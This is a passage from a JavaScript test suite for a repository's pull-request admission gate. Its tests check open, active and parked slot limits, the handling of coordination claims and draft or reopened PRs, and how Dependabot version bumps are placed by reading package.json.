  assert.match(judge(full[OPEN], full, { action: "opened", ...unread }).join(), /All 20 open PR slots/);
  assert.deepEqual(judge(full[OPEN - 1], full, unread), []);
  const failing = openingReader(() => { throw new Error("HTTP 502"); });
  assert.equal(failing(full[0]), null);
  // Evidence is read only when the limit seems reached, and once per PR.
  let reads = 0;
  const counting = openingReader(() => { reads++; return []; });
  assert.deepEqual(judge(full[OPEN - 1], full, { openingOf: counting }), []);
  assert.equal(reads, 0);
  assert.match(judge(full[OPEN], full, { openingOf: counting }).join(), /All 20 open PR slots/);
  judge(full[OPEN], full, { openingOf: counting });
  assert.equal(reads, OPEN);
});

test("an unclaimed draft uses one of the 10 active places; ready for review it uses only its open place", () => {
  const drafts = unclaimed(ACTIVE + 1, { draft: true });
  for (const pull of drafts.slice(0, ACTIVE)) assert.deepEqual(judge(pull, drafts), []);
  assert.match(judge(drafts[ACTIVE], drafts).join(), /All 10 active slots/);
  assert.deepEqual(judge({ ...drafts[ACTIVE], draft: false }, drafts), []);
  // An early ready PR that turns to draft is the late one: it is refused, after any event, and D10 is not.
  const early = { ...drafts[0], number: 4090, body: "Work item: OI-4350", created_at: "2026-12-05T09:00:00Z",
    head: { ...drafts[0].head, ref: "fix/early" }, draftAt: "2026-12-06T10:00:00Z" };
  const ten = drafts.slice(0, ACTIVE);
  for (const pull of ten) assert.deepEqual(judge(pull, [early, ...ten]), []);
  for (const action of ["converted_to_draft", "synchronize", "edited"]) {
    assert.match(judge(early, [early, ...ten], { action, draftAt: early.draftAt }).join(), /All 10 active slots/);
  }
  assert.deepEqual(judge({ ...early, draft: false }, [early, ...ten], { action: "ready_for_review" }), []);
  // Neither does a reopened PR whose old ACTIVE claim comes back with it.
  const back = { ...early, draft: false, draftAt: undefined, openedAt: "2026-12-06T10:00:00Z" };
  const old = { item: "OI-4350", branch: "fix/early", session: "s1", state: "ACTIVE", pull: back.number, openedAt: early.created_at };
  assert.deepEqual(judge(ten[ACTIVE - 1], [back, ...ten], { claims: [old] }), []);
  // Reopened as a draft, it needs a free active place although its old claim is still ACTIVE.
  const again = { ...back, draft: true };
  assert.match(judge(again, [again, ...ten], { claims: [old], openedAt: again.openedAt, reopened: true }).join(), /All 10 active slots/);
  // Claims and drafts share the same limit, for a PR and for a new reservation.
  assert.match(judge(drafts[1], drafts, { claims: active.slice(0, ACTIVE - 1) }).join(), /All 10 active slots/);
  assert.match(check({ pulls: drafts.slice(0, ACTIVE), claims: [], reserving: true }).join(), /All 10 active slots/);
  assert.deepEqual(check({ pulls: drafts.slice(0, ACTIVE - 1), claims: [], reserving: true }), []);
});

test("a claim whose PR is merged or closed holds no place, item or branch", () => {
  const spent = { ...claim, pull: 4090, openedAt };
  assert.equal(queueSummary({ pulls: [], claims: [spent] }),
    "active queue 0/20, historical 0, dependabot 0 (not in the 20), parked 0/30");
  assert.match(queueSummary({ pulls: [], claims: [claim] }), /active queue 1\/20/);
  const next = { ...pr, number: 4095, head: { ...pr.head, ref: "fix/next" } };
  assert.deepEqual(judge(next, [next], { claims: [spent] }), []);
  assert.deepEqual(check({ claims: [...active.slice(0, ACTIVE - 1), { ...spent, item: "OI-14", branch: "fix/old" }], reserving: true }), []);
  // The same claim with its PR open still holds all three.
  const open = { ...pr, number: 4090 };
  assert.match(judge(next, [next, open], { claims: [spent] }).join(), /existing open PR or coordination claim/);
  // The writer never signs an 11th ACTIVE claim: the closed one is finished first.
  const claims = [...active.slice(0, ACTIVE - 1), { ...spent, item: "OI-14", branch: "fix/old" }];
  assert.deepEqual(transition("reserve", {}, { claims }).problems, ["WIP_FINISH_CLOSED_CLAIMS_FIRST"]);
  assert.equal(transition("reserve", {}, { claims: claims.slice(1) }).problems.length, 0);
});

test("a bind still needs one ACTIVE claim; a PR's own reservation is not one", () => {
  const snapshot = { ...transitionSnapshot, pulls: [live], openings: { [live.number]: opening } };
  for (const claims of [[], [{ ...claim, state: "WAITING" }]]) {
    assert.match(evaluateOpeningBinding({ snapshot: { ...snapshot, claims }, pull: live, opening }).problems.join(), /one ACTIVE/);
  }
});

test("the opening evidence carries the moment a PR last left draft", () => {
  const pull = { ...pr, updated_at: "2026-12-09T12:00:00Z" };
  const events = [{ event: "ready_for_review", created_at: "2026-12-08T10:00:00Z" },
    { event: "convert_to_draft", created_at: "2026-12-08T11:00:00Z" },
    { event: "ready_for_review", created_at: "2026-12-08T12:00:00Z" }];
  assert.equal(openingPeriod(pull, "edited", () => []).readyAt, null);
  assert.equal(openingPeriod(pull, "edited", () => events).readyAt, "2026-12-08T12:00:00Z");
  assert.equal(openingPeriod(pull, "edited", () => events).draftAt, "2026-12-08T11:00:00Z");
  assert.equal(openingPeriod(pull, "converted_to_draft", () => []).draftAt, pull.updated_at);
  // Another PR's evidence dates its place from its last reopening.
  const cycle = [{ event: "closed", created_at: "2026-12-08T10:00:00Z" }, { event: "reopened", created_at: "2026-12-08T11:00:00Z" }];
  assert.equal(openingReader(() => cycle)(pull).openedAt, "2026-12-08T11:00:00Z");
  assert.equal(openingReader(() => cycle.slice(0, 1))(pull), null);
  // The event itself may not be listed yet.
  assert.equal(openingPeriod(pull, "ready_for_review", () => events).readyAt, pull.updated_at);
});

test("a version bump is placed by the head's package.json when the patch does not show its section", () => {
  const manifest = JSON.stringify({ name: "web", version: "1.0.0", scripts: { build: "1.0.0" },
    dependencies: { a: "1.0.0", b: "1.0.0", c: "1.0.0", d: "1.0.0", next: "15.0.1", z: "1.0.0" },
    pnpm: { overrides: { dependencies: { a: "1.0.0", b: "1.0.0", c: "1.0.0", next: "15.0.1" } } } }, null, 2) + "\n";
  const lines = manifest.split("\n");
  const bumpAt = (row, was = "15.0.0") => {
    const start = row; // one line of context before, 1-based
    return "@@ -" + start + ",3 +" + start + ",3 @@\n " + lines[row - 1] + "\n-" +
      lines[row].replace(/"[^"]*"(,?)$/, '"' + was + '"$1') + "\n+" + lines[row] + "\n " + lines[row + 1];
  };
  const scope = (patch, text = manifest) => dependabotScope([{ filename: "apps/web/package.json", status: "modified", patch }],
    new Map([["apps/web/package.json", text]]));
  const rows = lines.flatMap((line, i) => line.includes('"next"') ? [i] : []);
  assert.equal(rows.length, 2);
  assert.equal(scope(bumpAt(rows[0])), true, "a dependency deep in its section");
  assert.equal(dependabotScope([{ filename: "apps/web/package.json", status: "modified", patch: bumpAt(rows[0]) }]), false, "no manifest");
  assert.equal(scope(bumpAt(rows[1])), false, "a nested section that is only named dependencies");
  assert.equal(scope(bumpAt(lines.findIndex((l) => l.includes('"build"')), "0.9.0")), false, "a script");
  assert.equal(scope(bumpAt(lines.findIndex((l) => l.includes('"version"')), "0.9.0")), false, "a top-level key");
  assert.equal(scope(bumpAt(rows[0]), manifest.replace("15.0.1", "15.0.2")), false, "a patch that does not match the file");
  // The loader reads the manifest only for such a patch, at the exact head.
  const pull = { ...botPr, number: 4610, head: { ...botPr.head, ref: "dependabot/m", sha: "9".repeat(40) } };
  const reads = [];
  const load = (readText) => loadDependabotEvidence([pull], (path) => path.includes("/files")
    ? [{ filename: "apps/web/package.json", status: "modified", patch: bumpAt(rows[0]) }] : [depCommit(pull.head.sha)], readText);
  load(() => { throw new Error("HTTP 502"); });
  assert.equal(countAgentQueue({ ...registryWithQueue(), pulls: [pull] }).charged, 1);
  load((path) => { reads.push(path); return manifest; });
  assert.deepEqual(reads, ["repos/bandymuks1-stack/labourmarketai/contents/apps/web/package.json?ref=" + pull.head.sha]);
  assert.equal(countAgentQueue({ ...registryWithQueue(), pulls: [pull] }).dependabot, 1);
});

// The real queue that stopped all work on 2026-12-21/22: the gate said 23/20.
test("replay of 2026-12-22: 23/20 becomes 17/20 and every reviewed PR but one duplicate passes", () => {
  const replay = JSON.parse(readFileSync(new URL("./work-in-progress.replay.json", import.meta.url), "utf8"));
  const { pulls, comments, executor: pinnedExecutor } = replay;
  const register = readWorkRegistry(comments, "@bandymuks1-stack", pinnedExecutor);
  const readEvents = (open) => openingReader((path) => open.find((p) => path.includes("/issues/" + p.number + "/")).events);
  const isBot = (p) => p.user.login === "dependabot[bot]";
  // Before: 21 charged PRs, four of them version bumps whose section the patch does not show, plus two merged claims.
  const placedByPatch = pulls.filter((p) => isBot(p) && verifyDependabotPull({ ...p }, p.commits, p.files));
  const merged = register.claims.filter((c) => c.state === "ACTIVE" && !pulls.some((p) => p.number === c.pull));
  assert.deepEqual(merged.map((c) => c.pull), [4165, 4166]);
  assert.equal(pulls.length - placedByPatch.length + merged.length, 23);
  // Now.
  for (const p of pulls.filter(isBot)) {
    assert.equal(verifyDependabotPull(p, p.commits, p.files, new Map(Object.entries(p.manifests ?? {}))), true, "#" + p.number);
  }
  assert.equal(queueSummary({ ...register, pulls }),
    "active queue 17/20, historical 0, dependabot 8 (not in the 20), parked 0/30");
  const rows = [...new Set([...register.claims.map((c) => c.item), "FN-7.21",
    ...pulls.map((p) => p.body.replace("Work item: ", "").trim())])].filter(Boolean);
  const files = { coordination: rows.map((id) => "| " + id + " | row |").join("\n"),
    functions: rows.map((id) => "| " + id.replace("FN-", "") + " | row |").join("\n") };
  const verdict = (p, action, open = pulls) => evaluateAdmission({ ...register, ...files, ...openingPeriod(p, action, () => p.events),
    openingOf: readEvents(open), pulls: open, pull: p, action, owner: "@bandymuks1-stack", now: Date.parse("2026-12-22T01:43:00Z") });
  for (const action of ["synchronize", "edited"]) {
    const refused = pulls.filter((p) => verdict(p, action).length > 0);
    // #4180 names FN-7.15, which the paused claim of fix/cc/checkout-amount-check still holds.
    assert.deepEqual(refused.map((p) => p.number), [4180]);
    assert.deepEqual(verdict(refused[0], action), ["This item or branch has an existing open PR or coordination claim."]);
  }
  // Naming the free row it also changes is enough; no register write is needed.
  const renamed = pulls.map((p) => p.number === 4180 ? { ...p, body: "Work item: FN-7.21" } : p);
  assert.deepEqual(verdict(renamed.find((p) => p.number === 4180), "edited", renamed), []);
  // Drafting the PRs whose claims wait for the owner frees their places, reopened ones included.
  const waitingPulls = new Set(register.claims.filter((c) => c.state === "WAITING" && c.pull).map((c) => c.pull));
  assert.equal(queueSummary({ ...register, pulls: pulls.map((p) => waitingPulls.has(p.number) ? { ...p, draft: true } : p) }),
    "active queue 11/20, historical 0, dependabot 8 (not in the 20), parked 6/30");
  // Nine new PRs take those places. Marking #2441 ready then refuses #2441, never the newest one.
  const fresh = Array.from({ length: 9 }, (_, i) => ({ ...pulls[0], number: 4200 + i, draft: false, events: [],
    created_at: "2026-12-23T0" + i + ":00:00Z", body: "Work item: OI-" + (900 + i), head: { ...pulls[0].head, ref: "fix/new-" + i } }));
  files.coordination += fresh.map((p) => "\n| " + p.body.replace("Work item: ", "") + " | row |").join("");
  const full = [...fresh, ...pulls.map((p) => !waitingPulls.has(p.number) ? p : p.number === 2441
    ? { ...p, draft: false, events: [...p.events, { event: "ready_for_review", created_at: "2026-12-24T00:00:00Z" }] }
    : { ...p, draft: true })];
  assert.match(queueSummary({ ...register, pulls: full }), /active queue 21\/20/);
  for (const action of ["synchronize", "edited"]) {
    assert.deepEqual(verdict(fresh[8], action, full), []);
    assert.match(verdict(full.find((p) => p.number === 2441), action, full).join(), /All 20 open PR slots/);
  }
});

test("a later event on another PR never refuses an admitted PR; only the late one is refused", () => {
  const full = unclaimed(OPEN);
  const late = "2026-12-20T10:00:00Z";
  const before = { ...full[0], number: 4090, body: "Work item: OI-4350", created_at: "2026-12-05T09:00:00Z",
    head: { ...full[0].head, ref: "fix/before" } };
  const parked = { item: "OI-4350", branch: "fix/before", session: "s1", state: "WAITING", pull: before.number, openedAt: before.created_at };
  const everyAction = ["synchronize", "edited", "opened"];
  const keep = (other, claims = []) => {
    for (const action of everyAction) {
      for (const pull of full) assert.deepEqual(judge(pull, [other, ...full], { action, claims }), [], action);
    }
  };
  // A parked PR marked ready with no free place: refused at once and after every later event.
  assert.deepEqual(judge(full[OPEN - 1], [{ ...before, draft: true }, ...full], { claims: [parked] }), []);
  const ready = { ...before, readyAt: late };
  keep(ready, [parked]);
  for (const action of ["ready_for_review", "synchronize", "edited"]) {
    const leave = (open) => judge(ready, [ready, ...open], { action, claims: [parked], readyAt: late });
    assert.match(leave(full).join(), /All 20 open PR slots/, action);
    assert.deepEqual(leave(full.slice(1)), [], action);
  }
  // An old PR reopened.
  const reopened = { ...before, openedAt: late };
  keep(reopened);
  for (const action of ["reopened", "synchronize", "edited"]) {
    assert.match(judge(reopened, [reopened, ...full], { action, reopened: true, openedAt: late }).join(), /All 20 open PR slots/, action);
  }
  // An outsider's old fork PR reopened.
  keep({ ...reopened, head: { ...before.head, repo: { full_name: "someone/fork", id: 2 } } });
  // A Dependabot PR that a foreign commit turned into charged work.
  const registry = registryWithQueue();
  const bumped = { ...botPr, number: 4091, created_at: before.created_at, draft: false };
  assert.equal(countAgentQueue({ ...registry, pulls: [bumped] }).charged, 1);
  assert.deepEqual(judge(full[OPEN - 1], [bumped, ...full], { queue: registry.queue }), []);
  // A PR that takes a reserved branch under another item does not use a second place.
  const reservedBranch = { ...claim, branch: "fix/reserved", pull: null };
  const strayed = { ...before, created_at: late, head: { ...before.head, ref: "fix/reserved" } };
  assert.match(queueSummary({ pulls: [strayed], claims: [reservedBranch] }), /active queue 1\/20/);
});

test("pausing never parks a 31st PR and never takes a ready PR out of its place", () => {
  const [own] = unclaimed(1, { draft: true, body: "Work item: OI-12", head: { ref: claim.branch, sha, repo: headRepo } });
  const bind = { ...claim, pull: own.number, openedAt: own.created_at };
  const pause = (pull, others, claims, period = {}) => transition("pause", {}, { pulls: [pull, ...others], claims: [bind, ...claims],
    openings: { [pull.number]: { number: pull.number, reopened: false, openedAt: pull.created_at, ...period } } });
  const parkedRows = (count) => { const drafts = parkedDrafts(count, 4200); return [drafts, drafts.map(parkClaim)]; };
  assert.equal(pause(own, ...parkedRows(29)).claim.state, "WAITING");
  assert.deepEqual(pause(own, ...parkedRows(30)).problems, ["WIP_PARKED_LIMIT"]);
  // A refused latecomer opened before this PR left draft would rank ahead of a paused claim.
  const ready = { ...own, draft: false };
  const others = unclaimed(OPEN + 1).slice(1);
  const readyAt = "2026-12-06T10:00:00Z";
  assert.deepEqual(pause(ready, others, [], { readyAt }).problems, ["WIP_PAUSE_LOSES_PLACE"]);
  assert.equal(pause(ready, others.slice(1), [], { readyAt }).claim.state, "WAITING");
  assert.equal(pause(ready, others, []).claim.state, "WAITING");
});
